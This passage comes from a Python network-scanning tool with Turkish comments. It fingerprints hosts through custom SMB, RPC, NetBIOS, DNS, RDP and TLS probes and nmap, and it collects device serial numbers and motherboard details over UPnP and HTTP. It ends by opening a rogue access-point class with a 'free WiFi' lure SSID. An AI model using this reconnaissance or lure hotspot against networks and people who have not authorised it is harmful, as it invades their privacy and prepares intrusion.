        return "Bilinmiyor"
    try:
        return _MAC.lookup(mac.replace("-", ":"))
    except Exception:
        return "Bilinmiyor"


def hostname_of(ip):
    try:
        h = socket.gethostbyaddr(ip)[0].split(".")[0]
        if h and h != ip:
            return h
    except Exception:
        pass
    if IS_WIN:
        out = run(["nbtstat", "-A", ip], timeout=1.5)
        m = re.search(r"^\s*([A-Za-z0-9_-]+)\s+<00>\s+UNIQUE", out, re.M)
        if m:
            return m.group(1)
    return ""


def get_http_title(ip, ports):
    for p in (80, 8080):
        if p in ports:
            try:
                url = f"http://{ip}:{p}"
                req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
                with urllib.request.urlopen(req, timeout=1.0) as resp:
                    html = resp.read(4096).decode("utf-8", errors="ignore")
                    m = re.search(r"<title[^>]*>(.*?)</title>", html, re.I | re.S)
                    if m:
                        title = re.sub(r"\s+", " ", m.group(1)).strip()
                        if title and len(title) < 60:
                            return title
            except Exception:
                pass
    return ""


def _parse_version_from_text(port, text):
    """Ham servis yanıtından (banner/header) yazılım adı ve sürümünü ayrıştırır."""
    if not text:
        return ""
    # HTTP / RTSP Server veya X-Powered-By başlığı
    m_srv = re.search(r"^Server:\s*([^\r\n]+)", text, re.M | re.I)
    m_pwr = re.search(r"^X-Powered-By:\s*([^\r\n]+)", text, re.M | re.I)
    if m_srv:
        ver = m_srv.group(1).strip()
        if m_pwr:
            ver += f" ({m_pwr.group(1).strip()})"
        return ver[:80]
    if m_pwr:
        return m_pwr.group(1).strip()[:80]

    first = text.splitlines()[0].strip() if text.splitlines() else ""

    # SSH: SSH-2.0-OpenSSH_8.9p1 Ubuntu-...
    if port == 22 or first.startswith("SSH-"):
        m = re.match(r"SSH-[\d.]+-([^\s]+)(?:\s+(.+))?", first)
        if m:
            sw = m.group(1).replace("_", " ")
            extra = f" ({m.group(2).strip()[:30]})" if m.group(2) else ""
            return (sw + extra)[:80]

    # VNC: RFB 003.008
    if port == 5900 or first.startswith("RFB "):
        m = re.match(r"RFB\s+0*(\d+)\.0*(\d+)", first)
        if m:
            return f"VNC (RFB {m.group(1)}.{m.group(2)})"

    # FTP / SMTP / POP3 / IMAP
    if port in (21, 25, 110, 143):
        cleaned = re.sub(r"^(?:220[\s-]+|\+OK\s+|\*\s+OK\s+)", "", first, flags=re.I).strip()
        return cleaned[:80]

    # HTTP durum satırı
    if first.startswith("HTTP/"):
        return first[:60]

    return first[:80]


def _probe_smb(ip, port=445):
    """SMB2/SMB3 Negotiate Protocol isteği göndererek gerçek SMB sürümünü ve imzalama durumunu okur."""
    try:
        # 0x0311 (SMB 3.1.1) ek NegotiateContext gerektirdiği için Windows'ta hata döndürebilir;
        # standart SMB2/3 diyalektleriyle güvenli el sıkışma yapılır.
        dialects = (0x0202, 0x0210, 0x0300, 0x0302)
        hdr = (
            b"\xfeSMB"
            + struct.pack("<HHIHHIIQIIQ", 64, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0)
            + b"\x00" * 16
        )
        body = (
            struct.pack("<HHHHI", 36, len(dialects), 1, 0, 0)
            + b"\x00" * 16
            + b"\x00" * 8
            + b"".join(struct.pack("<H", d) for d in dialects)
        )
        payload = hdr + body
        pkt = b"\x00" + len(payload).to_bytes(3, "big") + payload

        with socket.create_connection((ip, port), timeout=1.0) as s:
            s.settimeout(1.0)
            s.sendall(pkt)
            resp = s.recv(512)
            if len(resp) >= 74 and resp[4:8] == b"\xfeSMB":
                nt_status = struct.unpack("<I", resp[12:16])[0]
                if nt_status == 0:
                    sec_mode, dialect = struct.unpack("<HH", resp[70:74])
                    d_map = {
                        0x0202: "SMB 2.0.2",
                        0x0210: "SMB 2.1",
                        0x0300: "SMB 3.0",
                        0x0302: "SMB 3.0.2",
                        0x0311: "SMB 3.1.1",
                        0x02FF: "SMB 2.x",
                    }
                    if dialect in d_map:
                        ver = d_map[dialect]
                        sign_txt = "İmzalama Zorunlu" if (sec_mode & 0x02) else ("İmzalama Aktif" if (sec_mode & 0x01) else "İmzalama Kapalı")
                        return f"{ver} ({sign_txt})", f"Dialect 0x{dialect:04x} · SecurityMode 0x{sec_mode:02x}"
                return "SMB2/SMB3 Servisi", f"SMB2 yanıtı alındı (NTSTATUS 0x{nt_status:08x})"
            if len(resp) >= 8 and resp[4:8] == b"\xffSMB":
                return "SMBv1 (Eski Protokol)", "Legacy SMBv1 yanıtı alındı"
    except Exception:
        pass
    return "", ""


def _probe_msrpc(ip, port=135):
    """DCE/RPC v5.0 Endpoint Mapper (EPMAP) Bind isteği ile Microsoft RPC sürümünü doğrular."""
    try:
        # DCE/RPC v5.0 Bind (frag_len=72, EPMAP UUID e1af8308-5d1f-11c9-91a4-08002b14a0fa v3.0)
        bind_pkt = bytes.fromhex(
            "05000b03100000004800000001000000"
            "b810b810000000000100000000000100"
            "0883afe11f5dc91191a408002b14a0fa"
            "03000000045d888aeb1cc9119fe80800"
            "2b10486002000000"
        )
        with socket.create_connection((ip, port), timeout=1.0) as s:
            s.settimeout(1.0)
            s.sendall(bind_pkt)
            resp = s.recv(256)
            if len(resp) >= 16 and resp[0] == 5:
                major, minor, ptype = resp[0], resp[1], resp[2]
                if ptype == 12:  # Bind Ack
                    sec_addr = ""
                    if len(resp) >= 26:
                        slen = struct.unpack("<H", resp[24:26])[0]
                        if 0 < slen <= 64 and len(resp) >= 26 + slen:
                            sec_addr = resp[26:26 + slen].rstrip(b"\x00").decode("ascii", errors="ignore")
                    banner = f"DCE/RPC Bind Ack · Endpoint: {sec_addr}" if sec_addr else "DCE/RPC Bind Ack"
                    return f"Microsoft DCE/RPC v{major}.{minor} (EPMAP)", banner
                if ptype == 13:  # Bind Nak
                    return f"Microsoft DCE/RPC v{major}.{minor}", "DCE/RPC Bind Nak"
    except Exception:
        pass
    return "", ""


def _probe_netbios(ip):
    """UDP 137 (NBNS Node Status) sorgusu ile NetBIOS makine adı ve çalışma grubunu çözer."""
    try:
        # Standart NBSTAT '*' sorgusu
        query = (
            b"\x82\x28\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00"
            b"\x20CKAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\x00"
            b"\x00\x21\x00\x01"
        )
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(0.9)
            s.sendto(query, (ip, 137))
            resp, _ = s.recvfrom(1024)
            if len(resp) > 57:
                num_names = resp[56]
                host_name = ""
                group_name = ""
                idx = 57
                for _ in range(min(num_names, 16)):
                    if idx + 18 > len(resp):
                        break
                    raw_n = resp[idx:idx + 15].decode("ascii", errors="ignore").strip()
                    suffix = resp[idx + 15]
                    flags = struct.unpack(">H", resp[idx + 16:idx + 18])[0]
                    is_group = bool(flags & 0x8000)
                    if raw_n and not raw_n.startswith("\x01"):
                        if is_group and not group_name and suffix == 0x00:
                            group_name = raw_n
                        elif not is_group and not host_name and suffix in (0x00, 0x20):
                            host_name = raw_n
                    idx += 18
                if host_name or group_name:
                    full = f"{group_name}\\{host_name}" if (group_name and host_name) else (host_name or group_name)
                    return f"NetBIOS-SSN ({full})", f"NBNS Adı: {full}"
    except Exception:
        pass
    return "NetBIOS Session Service (SMB/NBSS)", "TCP/139 oturum servisi açık"


def _probe_dns(ip):
    """UDP 53 üzerinden CHAOS version.bind sorgusu ile DNS sunucu sürümünü okur."""
    try:
        # version.bind TXT CH
        pkt = bytes.fromhex(
            "123401000001000000000000"
            "0776657273696f6e0462696e6400"
            "00100003"
        )
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(0.8)
            s.sendto(pkt, (ip, 53))
            resp, _ = s.recvfrom(512)
            if len(resp) >= 12 and resp[:2] == b"\x12\x34":
                ancount = struct.unpack(">H", resp[6:8])[0]
                if ancount > 0:
                    # TXT yanıt metnini paket sonundan yakala
                    txt_m = re.findall(rb"[A-Za-z0-9._/\- ]{4,50}", resp[28:])
                    for cand in reversed(txt_m):
                        s_cand = cand.decode("ascii", errors="ignore").strip()
                        if s_cand and s_cand.lower() not in ("version", "bind"):
                            return f"DNS ({s_cand})", f"version.bind: {s_cand}"
                return "DNS Sunucu (UDP/TCP 53)", "DNS sorgusuna yanıt verdi"
    except Exception:
        pass
    return "DNS Servisi", ""


def probe_service_banner(ip, port):
    """Port açıksa protokole özel yoklama yapar; (version, raw_banner) döndürür."""
    # Windows / SMB / RPC / NetBIOS ikili protokolleri
    if port == 445:
        return _probe_smb(ip, port)
    if port == 135:
        return _probe_msrpc(ip, port)
    if port == 139:
        return _probe_netbios(ip)
    if port == 53:
        return _probe_dns(ip)
    if port == 62078:
        return "Apple lockdownd (iOS Wi-Fi Sync)", "Apple Mobil Cihaz Senkronizasyon Servisi"

    # HTTPS / TLS portları
    if port in (443, 8443):
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            with socket.create_connection((ip, port), timeout=0.9) as raw_sock:
                with ctx.wrap_socket(raw_sock, server_hostname=ip) as ss:
                    ss.settimeout(0.9)
                    tls_ver = ss.version() or "TLS"
                    req = f"HEAD / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: NetGuard-SOC/5.0\r\nConnection: close\r\n\r\n"
                    ss.sendall(req.encode("ascii", errors="ignore"))
                    data = ss.recv(1024).decode("utf-8", errors="ignore").strip()
                    ver = _parse_version_from_text(port, data)
                    first_line = data.splitlines()[0].strip() if data else ""
                    if ver and not ver.startswith("HTTP/"):
                        return f"{ver} [{tls_ver}]", first_line[:80]
                    return f"HTTPS ({tls_ver})", first_line[:80]
        except Exception:
            return "HTTPS / TLS", ""

    # MySQL (3306) ikili el sıkışma paketi
    if port == 3306:
        try:
            with socket.create_connection((ip, port), timeout=0.8) as s:
                s.settimeout(0.8)
                raw = s.recv(256)
                if len(raw) > 6 and raw[4] == 0x0A:
                    end = raw.find(b"\x00", 5)
                    if end != -1:
                        ver_str = raw[5:end].decode("utf-8", errors="ignore").strip()
                        return f"MySQL / MariaDB {ver_str}", f"Protocol v10 · {ver_str}"
        except Exception:
            pass
        return "", ""

    # RDP (3389) X.224 Connection Request
    if port == 3389:
        try:
            with socket.create_connection((ip, port), timeout=0.8) as s:
                s.settimeout(0.8)
                rdp_req = bytes.fromhex("030000130ee000000000000100080003000000")
                s.sendall(rdp_req)
                resp = s.recv(64)
                if len(resp) >= 11 and resp[0] == 0x03:
                    return "Microsoft RDP (TLS/CredSSP)", f"TPKT Yanıtı ({len(resp)} bayt)"
        except Exception:
            pass
        return "", ""

    # Standart TCP yoklaması (HTTP, RTSP, SSH, FTP, SMTP, VNC, vb.)
    try:
        with socket.create_connection((ip, port), timeout=0.8) as s:
            s.settimeout(0.8)
            if port in (80, 8080, 5000, 8008, 631):
                req = f"HEAD / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: NetGuard-SOC/5.0\r\nConnection: close\r\n\r\n"
                s.sendall(req.encode("ascii", errors="ignore"))
            elif port == 554:
                s.sendall(f"OPTIONS rtsp://{ip}:554/ RTSP/1.0\r\nCSeq: 1\r\n\r\n".encode("ascii"))
            raw = s.recv(1024)
            if port == 23:
                cleaned = bytes(b for b in raw if 32 <= b <= 126 or b in (10, 13))
                data = cleaned.decode("ascii", errors="ignore").strip()
            else:
                data = raw.decode("utf-8", errors="ignore").strip()
            ver = _parse_version_from_text(port, data)
            first_line = data.splitlines()[0].strip() if data else ""
            return ver, first_line[:80]
    except Exception:
        return "", ""


def open_ports(ip):
    found = []
    for p in PORTS:
        try:
            with socket.create_connection((ip, p), timeout=0.18):
                found.append(p)
        except OSError:
            pass
    return found


def _find_nmap_bin():
    """Sistemde kurulu nmap ikili dosyasının yolunu bulur."""
    found = shutil.which("nmap")
    if found:
        return found
    if IS_WIN:
        for cand in (
            r"C:\Program Files (x86)\Nmap\nmap.exe",
            r"C:\Program Files\Nmap\nmap.exe",
        ):
            if os.path.exists(cand):
                return cand
    return None


def get_active_wifi_context(target_ip=""):
    """Taramanın yapıldığı ağ (SSID/Alt Ağ) ve Wi-Fi/Ağ adaptörü bilgisini döndürür."""
    tr = CTX.get("traffic")
    sc = CTX.get("scanner")
    fw = CTX.get("fake_wifi")

    iface = tr.iface if tr else "-"
    subnet = str(sc.net) if sc else "-"
    ssid = ""
    adapter = ""

    if target_ip.startswith("192.168.137.") and fw and fw.active:
        iface = fw.virtual_iface or iface
        subnet = "192.168.137.0/24"
        ssid = f"{fw.ssid} (Sahte Wi-Fi)"
        adapter = "Microsoft Wi-Fi Direct Virtual Adapter"
    elif IS_WIN:
        out = run(["netsh", "wlan", "show", "interfaces"], timeout=2.5)
        m_desc = re.search(r"^\s*(?:Description|Açıklama)\s*:\s*(.+)$", out, re.M | re.I)
        m_ssid = re.search(r"^\s*SSID\s*:\s*(.+)$", out, re.M | re.I)
        if m_desc:
            adapter = m_desc.group(1).strip()
        if m_ssid:
            ssid = m_ssid.group(1).strip()

    return {
        "iface": iface,
        "adapter": adapter or iface,
        "ssid": ssid or "Kablolu / Yerel Ağ",
        "subnet": subnet,
    }


def _run_nmap_sv(ip):
    """Nmap -sV ile PORT, STATE, SERVICE, VERSION taraması yapar."""
    nmap_bin = _find_nmap_bin()
    if not nmap_bin:
        return None, None
    try:
        cmd = [nmap_bin, "-sV", "-T4", "--open", "--version-intensity", "5", ip]
        out = run(cmd, timeout=45)
        if not out or "Nmap scan report" not in out:
            return None, None
        found = []
        pat = re.compile(r"^(\d+)/(tcp|udp)\s+(\S+)\s+(\S+)(?:\s+(.*))?$")
        for line in out.splitlines():
            m = pat.match(line.strip())
            if not m:
                continue
            p_num = int(m.group(1))
            proto = m.group(2)
            state = m.group(3)
            service = m.group(4)
            version = (m.group(5) or "").strip()
            found.append({
                "port": p_num,
                "proto": proto,
                "port_str": f"{p_num}/{proto}",
                "state": state,
                "service": service,
                "version": version or "Sürüm tespit edilemedi",
                "banner": ""
            })
        return found, "Nmap -sV"
    except Exception:
        return None, None




def detect_serial_from_ip(ip: str):
    """Açık servisler (UPnP/SSDP XML, HTTP durum/bilgi uç noktaları, banner) üzerinden seri numarası arar."""
    ip = (ip or "").strip()
    if not ip:
        return ""

    # 1. Yaygın UPnP / Cihaz Bilgi XML & JSON yolları (HTTP 80 / 8080 / 5000)
    probe_paths = [
        "/device.xml", "/description.xml", "/upnp/device.xml", "/rootDesc.xml",
        "/api/status", "/api/v1/system/info", "/cgi-bin/magicBox.cgi?action=getSystemInfo",
        "/info.json", "/system/info"
    ]
    serial_patterns = [
        r"<serialNumber[^>]*>\s*([^<\r\n]{3,64})\s*</serialNumber>",
        r'"serial(?:_?number|No|Num)?"\s*:\s*"([^"\r\n]{3,64})"',
        r"(?:Serial\s*(?:Number|No|#)|Seri\s*No)\s*[:=]\s*([A-Za-z0-9\-_./]{4,48})",
    ]

    for port in (80, 8080, 5000):
        try:
            with socket.create_connection((ip, port), timeout=0.25):
                pass
        except OSError:
            continue

        for pth in probe_paths[:5]:
            try:
                url = f"http://{ip}:{port}{pth}"
                req = urllib.request.Request(url, headers={"User-Agent": "NetGuard-SOC/5.0"})
                with urllib.request.urlopen(req, timeout=0.6) as resp:
                    body = resp.read(8192).decode("utf-8", errors="ignore")
                    for pat in serial_patterns:
                        m = re.search(pat, body, re.I)
                        if m:
                            val = m.group(1).strip()
                            if val and val.lower() not in ("none", "null", "unknown", "000000", "n/a"):
                                return val[:48]
            except Exception:
                continue

    # 2. SSDP M-SEARCH (UDP 1900) LOCATION başlığından XML okuma
    try:
        ssdp_req = (
            "M-SEARCH * HTTP/1.1\r\n"
            "HOST: 239.255.255.250:1900\r\n"
            'MAN: "ssdp:discover"\r\n'
            "MX: 1\r\n"
            "ST: ssdp:all\r\n\r\n"
        ).encode("ascii")
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.settimeout(0.5)
            s.sendto(ssdp_req, (ip, 1900))
            while True:
                try:
                    data, addr = s.recvfrom(2048)
                except socket.timeout:
                    break
                if addr and addr[0] == ip:
                    txt = data.decode("utf-8", errors="ignore")
                    m_loc = re.search(r"^LOCATION:\s*(\S+)", txt, re.M | re.I)
                    if m_loc:
                        loc_url = m_loc.group(1).strip()
                        try:
                            req = urllib.request.Request(loc_url, headers={"User-Agent": "NetGuard-SOC/5.0"})
                            with urllib.request.urlopen(req, timeout=0.6) as resp:
                                xml_b = resp.read(8192).decode("utf-8", errors="ignore")
                                for pat in serial_patterns:
                                    m_s = re.search(pat, xml_b, re.I)
                                    if m_s:
                                        val = m_s.group(1).strip()
                                        if val and len(val) >= 3:
                                            return val[:48]
                        except Exception:
                            pass
    except Exception:
        pass

    return ""


def detect_motherboard_info(ip: str):
    """
    Açık servisler (UPnP/SSDP XML, HTTP/HTTPS durum & sistem API'leri, banner/başlıklar)
    üzerinden anakart / donanım üreticisi, model adı ve seri numarası ipuçlarını arar ve
    bulunan anakart/model verisini sorgulanabilir (NVD/referans/sorgu metni) biçimde döndürür.
    Not: Uzak sistemde kimlik doğrulaması veya yönetim servisi (WMI/WinRM/SSH/SNMP) açık değilse
    donanım/anakart bilgisi yalnızca açık ağ/servis/UPnP/HTTP/banner verilerinden çıkarılabilir.
    """
    ip = (ip or "").strip()
    found_vendor = ""
    found_model = ""
    found_serial = ""
    found_source = ""
    found_raw = ""

    if not ip:
        return {
            "motherboard": "-",
            "vendor": "-",
            "model": "-",
            "serial": "-",
            "source": "-",
            "query": "",
            "raw": "",
        }

    board_vendors = (
        "ASUS", "ASUSTeK", "MSI", "Micro-Star", "Gigabyte", "ASRock",
        "EVGA", "Biostar", "Supermicro", "Intel", "Lenovo", "Dell",
        "HP", "Hewlett-Packard", "Apple", "NZXT", "Colorful", "MachCreator"
    )
    board_models = (
        r"(?:PRIME|ROG\s*(?:STRIX|MAXIMUS|CROSSHAIR|ZENITH)?|TUF\s*(?:GAMING)?|PROART)"
        r"[\s\-][A-Z0-9]{2,12}(?:-[A-Z0-9]{1,8})*",
        r"(?:MPG|MAG|MEG|PRO)[\s\-][A-Z0-9]{2,12}(?:-[A-Z0-9]{1,8})*",
        r"(?:AORUS|EAGLE|GAMING\s*[A-Z0-9]{1,8}|UD|B\d{3}|Z\d{3}|X\d{3}|H\d{3})[\s\-][A-Z0-9]{1,10}",
        r"(?:TAICHI|PHANTOM\s*GAMING|STEEL\s*LEGEND|PRO\s*[A-Z0-9]{2,8})[\s\-][A-Z0-9]{1,10}",
    )

    def _inspect_text(blob: str, src_label: str):
        nonlocal found_vendor, found_model, found_serial, found_source, found_raw
        if not blob:
            return

        # 1. Anakart üreticisi
        if not found_vendor:
            for bv in board_vendors:
                if re.search(r"\b" + re.escape(bv) + r"\b", blob, re.I):
                    found_vendor = "ASUS" if bv.lower().startswith(("asus", "rog", "tuf", "prime")) else (
                        "MSI" if bv.lower().startswith(("msi", "micro-star", "mpg", "mag", "meg")) else (
                            "Gigabyte" if bv.lower() in ("gigabyte", "aorus") else (
                                "HP" if bv.lower().startswith("hewlett") else bv
                            )
                        )
                    )
                    found_source = src_label
                    break

        # 2. Anakart model kodu / adı
        if not found_model:
            for mp in board_models:
                m_mod = re.search(mp, blob, re.I)
                if m_mod:
                    cand_m = re.sub(r"\s+", " ", m_mod.group(0)).strip()
                    if len(cand_m) >= 4:
                        found_model = cand_m
                        found_source = src_label
                        break

        # 3. Anakart / kart seri numarası alanı
        if not found_serial:
            ser_pats = [
                r"(?:motherboard|baseboard|board|mainboard)[_\s-]*(?:serial|sn|no)[:=\"\s]+([A-Za-z0-9\-_.]{4,40})",
                r"<modelName[^>]*>\s*([^<\r\n]{3,60})\s*</modelName>",
                r'"(?:motherboard|board|mainboard|modelName)"\s*:\s*"([^"\r\n]{3,60})"',
            ]
            for sp in ser_pats:
                m_s = re.search(sp, blob, re.I)
                if m_s:
                    val_s = re.sub(r"\s+", " ", m_s.group(1)).strip()
                    if val_s and val_s.lower() not in ("none", "null", "unknown", "n/a"):
                        if "modelName" in sp and not found_model:
                            found_model = val_s
                        elif "modelName" not in sp:
                            found_serial = val_s
                        found_source = src_label
                        break

        if (found_vendor or found_model or found_serial) and not found_raw:
            found_raw = re.sub(r"\s+", " ", blob).strip()[:160]

    # A) Açık HTTP / UPnP uç noktalarını kontrol et
    paths = [
        "/device.xml", "/description.xml", "/upnp/device.xml", "/rootDesc.xml",
        "/api/status", "/api/v1/system/info", "/info.json", "/system/info", "/"
    ]
    for port in (80, 8080, 5000):
        try:
            with socket.create_connection((ip, port), timeout=0.25):
                pass
        except OSError:
            continue
        for pth in paths:
            try:
                url = f"http://{ip}:{port}{pth}"
                req = urllib.request.Request(url, headers={"User-Agent": "NetGuard-SOC/5.0"})
                with urllib.request.urlopen(req, timeout=0.6) as resp:
                    hdr_txt = "\n".join(f"{k}: {v}" for k, v in resp.headers.items())
                    body_txt = resp.read(6144).decode("utf-8", errors="ignore")
                    _inspect_text(hdr_txt + "\n" + body_txt, f"HTTP:{port}{pth}")
                    if found_vendor and found_model:
                        break
            except Exception:
                continue
        if found_vendor and found_model:
            break

    # B) SSDP M-SEARCH yanıtından anakart/model ipucu
    if not (found_vendor and found_model):
        try:
            ssdp_req = (
                "M-SEARCH * HTTP/1.1\r\n"
                "HOST: 239.255.255.250:1900\r\n"
                'MAN: "ssdp:discover"\r\n'
                "MX: 1\r\n"
                "ST: ssdp:all\r\n\r\n"
            ).encode("ascii")
            with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
                s.settimeout(0.5)
                s.sendto(ssdp_req, (ip, 1900))
                while True:
                    try:
                        data, addr = s.recvfrom(2048)
                    except socket.timeout:
                        break
                    if addr and addr[0] == ip:
                        _inspect_text(data.decode("utf-8", errors="ignore"), "SSDP:1900")
        except Exception:
            pass

    # C) Açık port banner'larından (SSH/HTTP/HTTPS/SMB) üretici/model ipucu
    if not (found_vendor and found_model):
        for p_chk in (22, 80, 443, 8080):
            try:
                with socket.create_connection((ip, p_chk), timeout=0.35):
                    pass
            except OSError:
                continue
            ver_txt, ban_txt = probe_service_banner(ip, p_chk)
            _inspect_text(f"{ver_txt} {ban_txt}", f"Banner:{p_chk}")

    combined_parts = [x for x in (found_vendor, found_model) if x]
    board_label = " ".join(dict.fromkeys(combined_parts)) if combined_parts else "-"
    if found_serial and board_label != "-":
        board_label = f"{board_label} (SN: {found_serial})"
    elif found_serial and board_label == "-":
        board_label = f"SN: {found_serial}"

    query_str = " ".join(dict.fromkeys([x for x in (found_vendor, found_model, "motherboard") if x])) if (found_vendor or found_model) else ""

    return {
        "motherboard": board_label,
        "vendor": found_vendor or "-",
        "model": found_model or "-",
        "serial": found_serial or "-",
        "source": found_source or "-",
        "query": query_str,
        "raw": found_raw,
    }


def deep_scan_device(ip):
    """Seçilen tek IP için Nmap -sV (varsa) veya paralel dahili probe ile PORT/STATE/SERVICE/VERSION taraması yapar."""
    net_info = get_active_wifi_context(ip)
    nmap_ports, engine = _run_nmap_sv(ip)

    if nmap_ports is not None:
        found = nmap_ports
    else:
        engine = "Dahili Active Probe (Nmap kurulu değil)"

        def check_port(p):
            try:
                with socket.create_connection((ip, p), timeout=0.4):
                    pass
            except OSError:
                return None
            version, banner = probe_service_banner(ip, p)
            return {
                "port": p,
                "proto": "tcp",
                "port_str": f"{p}/tcp",
                "state": "open",
                "service": PORT_NAMES.get(p, "unknown"),
                "version": version or "Sürüm tespit edilemedi",
                "banner": banner
            }

        with ThreadPoolExecutor(16) as ex:
            results = list(ex.map(check_port, PORTS))
        found = [r for r in results if r is not None]

    lat = ping_once(ip, 1000)
    host = hostname_of(ip)
    serial_no = detect_serial_from_ip(ip)
    board_info = detect_motherboard_info(ip)
    return {
        "ip": ip,
        "ports": found,
        "ping_ms": lat,
        "hostname": host,
        "serial_number": serial_no or "-",
        "motherboard": board_info.get("motherboard") or "-",
        "motherboard_info": board_info,
        "engine": engine,
        "network_info": net_info,
    }


def _detect_mac_label(text_blob: str, vendor_blob: str = "", ports=None, ttl: Optional[int] = None) -> str:
    ports = ports or []
    blob = f"{text_blob} {vendor_blob}".lower()
    explicit_rules = [
        ("macbook pro", "Apple MacBook Pro"),
        ("macbook-pro", "Apple MacBook Pro"),
        ("macbook air", "Apple MacBook Air"),
        ("macbook-air", "Apple MacBook Air"),
        ("macbook", "Apple MacBook"),
        ("mbp", "Apple MacBook Pro"),
        ("mba", "Apple MacBook Air"),
        ("imac", "Apple iMac"),
        ("mac-studio", "Apple Mac Studio"),
        ("macstudio", "Apple Mac Studio"),
        ("mac-mini", "Apple Mac mini"),
        ("macmini", "Apple Mac mini"),
        ("mac-pro", "Apple Mac Pro"),
        ("macpro", "Apple Mac Pro"),
        ("iphone", "Apple iPhone"),
        ("ipad", "Apple iPad"),
    ]
    for needle, label in explicit_rules:
        if needle in blob:
            return label

    has_macos_signal = any(k in blob for k in ("darwin", "macos", "mac-os", "macbook", "mbp", "mba", "imac", "mac-mini", "macmini", "mac-studio", "macstudio", "mac-pro", "macpro")) or (548 in ports)
    if has_macos_signal:
        if any(k in blob for k in ("desktop", "studio", "mini", "imac", "mac-pro", "macpro")):
            return "Apple Mac"
        return "Apple MacBook"

    has_apple_signal = (
        "apple" in blob
        or "airplay" in blob
        or "raop" in blob
        or "companion-link" in blob
        or (62078 in ports)
    )
    if has_apple_signal:
        if any(k in blob for k in ("laptop", "notebook", "pc", "bilgisayar")):
            return "Apple MacBook"
        if 62078 in ports or "iphone" in blob or "ipad" in blob:
            return "Apple iPhone / iPad"
        return "Apple Cihaz (iPhone/Mac)"
    return ""


def _detect_brand_model_label(text_blob: str, vendor_blob: str = "", ports=None, ttl: Optional[int] = None):
    ports = ports or []
    blob = f"{text_blob} {vendor_blob}".lower()

    mac_lbl = _detect_mac_label(text_blob, vendor_blob, ports=ports, ttl=ttl)
    if mac_lbl:
        return mac_lbl

    # Model / marka ipuçları (öncelikli)
    model_rules = [
        ("galaxy s", "Samsung Galaxy S"),
        ("galaxy a", "Samsung Galaxy A"),
        ("galaxy note", "Samsung Galaxy Note"),
        ("galaxy tab", "Samsung Galaxy Tab"),
        ("galaxy", "Samsung Galaxy"),
        ("redmi note", "Xiaomi Redmi Note"),
        ("redmi", "Xiaomi Redmi"),
        ("poco", "Xiaomi POCO"),
        ("xiaomi", "Xiaomi Telefon"),
        ("mi-", "Xiaomi Cihaz"),
        ("huawei", "Huawei Cihaz"),
        ("honor", "Honor Cihaz"),
        ("oneplus", "OnePlus Telefon"),
        ("oppo", "Oppo Telefon"),
        ("vivo", "Vivo Telefon"),
        ("realme", "Realme Telefon"),
        ("pixel", "Google Pixel"),
        ("thinkpad", "Lenovo ThinkPad"),
        ("ideapad", "Lenovo IdeaPad"),
        ("lenovo", "Lenovo PC"),
        ("latitude", "Dell Latitude"),
        ("inspiron", "Dell Inspiron"),
        ("dell", "Dell PC"),
        ("probook", "HP ProBook"),
        ("elitebook", "HP EliteBook"),
        ("pavilion", "HP Pavilion"),
        ("hewlett", "HP Cihaz"),
        ("asus", "ASUS Cihaz"),
        ("msi", "MSI Cihaz"),
        ("acer", "Acer Cihaz"),
        ("surface", "Microsoft Surface"),
        ("xbox", "Microsoft Xbox"),
        ("playstation", "Sony PlayStation"),
        ("bravia", "Sony Bravia TV"),
        ("chromecast", "Google Chromecast"),
        ("raspberry", "Raspberry Pi"),
    ]
    for needle, label in model_rules:
        if needle in blob:
            return label

    if 62078 in ports or "apple" in blob:
        return "Apple Cihaz (iPhone/Mac)"
    if "samsung" in blob:
        return "Samsung Cihaz"
    if "desktop-" in blob or "win-" in blob or "laptop-" in blob or 3389 in ports:
        return "Windows Bilgisayar"
    if 445 in ports and ttl is not None and ttl > 64:
        return "Windows Bilgisayar"
    if ttl is not None:
        if ttl <= 64 and any(k in blob for k in ("linux", "ubuntu", "debian", "centos", "rasp")):
            return "Linux Cihaz"
    return ""


def guess_type(ip, mac, vendor, host, ports, http_title, gateway, own_ip, ttl=None):
    if ip == own_ip:
        return "Bu Bilgisayar (Admin)"
    if ip == gateway:
        return "Modem / Gateway"
    if http_title:
        return f"Web ({http_title})"
    if 554 in ports:
        return "IP Kamera"
    if 9100 in ports or 631 in ports:
        return "Yazıcı"
    if 8008 in ports or 8009 in ports:
        return "Chromecast / Smart TV"

    bm = _detect_brand_model_label(host or "", vendor or "", ports=ports, ttl=ttl)
    if bm:
        return bm

    v = (vendor or "").lower()
    for key, label in VENDOR_HINTS:
        if key in v:
            return label
    if 445 in ports or 3389 in ports:
        return "Windows Bilgisayar"
    if 22 in ports and any(k in (host or "").lower() for k in ("linux", "ubuntu", "debian", "centos", "server", "rasp")):
        return "Linux / Sunucu"
    try:
        if int(mac[1], 16) & 2:
            return "Mobil Cihaz (Gizli MAC)"
    except (ValueError, IndexError):
        pass
    return "Bilinmiyor"


# ---------------------------------------------------------------- Sahte Wi-Fi (Rogue AP / Hotspot) Yöneticisi
class FakeWifiManager:
    def __init__(self):
        self.active = False
        self.ssid = "Ucretsiz_WiFi_5G"
        self.password = "12345678"
        self.virtual_iface = None
        self.virtual_ip = None

    def get_status(self):
        if not IS_WIN:
            return {"active": False, "ssid": self.ssid, "password": self.password,
                    "clients": 0, "virtual_iface": None, "virtual_ip": None}
        ps = (
            "$cp = [Windows.Networking.Connectivity.NetworkInformation,Windows.Networking.Connectivity,ContentType=WindowsRuntime]::GetInternetConnectionProfile();"
            "if($cp){"
            "$tm = [Windows.Networking.NetworkOperators.NetworkOperatorTetheringManager,Windows.Networking.NetworkOperators,ContentType=WindowsRuntime]::CreateFromConnectionProfile($cp);"
            "Write-Output ('STATE:' + $tm.TetheringOperationalState);"
            "Write-Output ('CLIENTS:' + $tm.ClientCount);"
            "Write-Output ('SSID:' + $tm.GetCurrentAccessPointConfiguration().Ssid);"
            "}"
        )
